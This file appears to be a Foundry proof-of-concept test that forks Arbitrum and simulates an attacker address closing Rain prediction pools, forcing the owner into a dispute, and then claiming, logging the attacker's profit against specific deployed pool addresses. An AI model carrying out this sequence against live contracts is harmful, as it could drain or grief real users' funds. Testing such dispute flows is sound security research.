// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); }
interface IRainPool {
    function closePool(uint256) external;
    function enterOption(uint256,uint256) external;
    function claim() external;
    function openDispute() external;
    function chooseWinner(uint256) external;
    function allFunds() external view returns (uint256);
    function poolFinalized() external view returns (bool);
    function resolver() external view returns (address);
    function resolutionProposer() external view returns (address);
    function resolverBond() external view returns (uint256);
    function winner() external view returns (uint256);
    function poolOwner() external view returns (address);
    function DISPUTE_WINDOW() external view returns (uint256);
    function endTime() external view returns (uint256);
    function baseToken() external view returns (address);
}
contract RainDisputeTest is Test {
    uint256 constant PIN=535522070;
    address constant USDT=0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
    address constant RAIN=0x25118290e6A5f4139381D072181157035864099d;
    address attacker=address(0xBEEF);
    function setUp() public { vm.createSelectFork(vm.envString("ARB_RPC_URL"), PIN); }
    function _disputeCase(address pool,address token,uint256 dealAmt) internal {
        IRainPool p=IRainPool(pool);
        deal(token, attacker, dealAmt);
        uint256 a0=IERC20(token).balanceOf(attacker);
        vm.startPrank(attacker);
        IERC20(token).approve(pool,type(uint256).max);
        p.closePool(999);
        vm.stopPrank();
        uint256 bond=p.resolverBond();
        address owner=p.poolOwner();
        deal(token, owner, dealAmt);
        uint256 o0=IERC20(token).balanceOf(owner);
        vm.startPrank(owner);
        IERC20(token).approve(pool,type(uint256).max);
        p.openDispute();
        vm.stopPrank();
        uint256 feePaid=o0-IERC20(token).balanceOf(owner);
        address newResolver=p.resolver();
        emit log_named_address("pool",pool);
        emit log_named_uint("bond_at_risk",bond);
        emit log_named_uint("dispute_fee_paid",feePaid);
        emit log_named_address("new_resolver",newResolver);
        vm.prank(newResolver);
        p.chooseWinner(1);
        vm.warp(block.timestamp + p.DISPUTE_WINDOW() + 2);
        vm.prank(attacker);
        p.claim();
        uint256 a1=IERC20(token).balanceOf(attacker);
        emit log_named_int("attacker_pnl_after_dispute",int256(a1)-int256(a0));
        emit log_named_uint("attacker_balance_change_abs", a0>a1?a0-a1:a1-a0);
    }
    function testDisputeEndedUSDT() public { _disputeCase(0x729bF9bcf0ef11dF5C33a3597A58BCDc270bD2C7,USDT,1000e6); }
    function testDisputeBigRAIN() public { _disputeCase(0x373294BC2f56e495714C19C4E94e28dD7b89df66,RAIN,1000000e18); }
    function testDisputeLivePool() public {
        address pool=0x0000ee6167936E03B58d80D2F4a3A5B6EEC86f6f;
        IRainPool p=IRainPool(pool);
        deal(USDT,attacker,1000e6);
        uint256 a0=IERC20(USDT).balanceOf(attacker);
        vm.startPrank(attacker);
        IERC20(USDT).approve(pool,type(uint256).max);
        p.enterOption(3,3e6);
        p.closePool(3);
        vm.stopPrank();
        uint256 bond=p.resolverBond();
        address owner=p.poolOwner();
        deal(USDT,owner,1000e6);
        uint256 o0=IERC20(USDT).balanceOf(owner);
        vm.startPrank(owner);
        IERC20(USDT).approve(pool,type(uint256).max);
        p.openDispute();
        vm.stopPrank();
        uint256 feePaid=o0-IERC20(USDT).balanceOf(owner);
        address newResolver=p.resolver();
        emit log_named_uint("live_bond_at_risk",bond);
        emit log_named_uint("live_dispute_fee",feePaid);
        emit log_named_address("live_new_resolver",newResolver);
        vm.prank(newResolver);
        p.chooseWinner(1);
        vm.warp(block.timestamp + p.DISPUTE_WINDOW() + 2);
        vm.prank(attacker);
        p.claim();
        uint256 a1=IERC20(USDT).balanceOf(attacker);
        emit log_named_int("live_attacker_pnl",int256(a1)-int256(a0));
    }
}
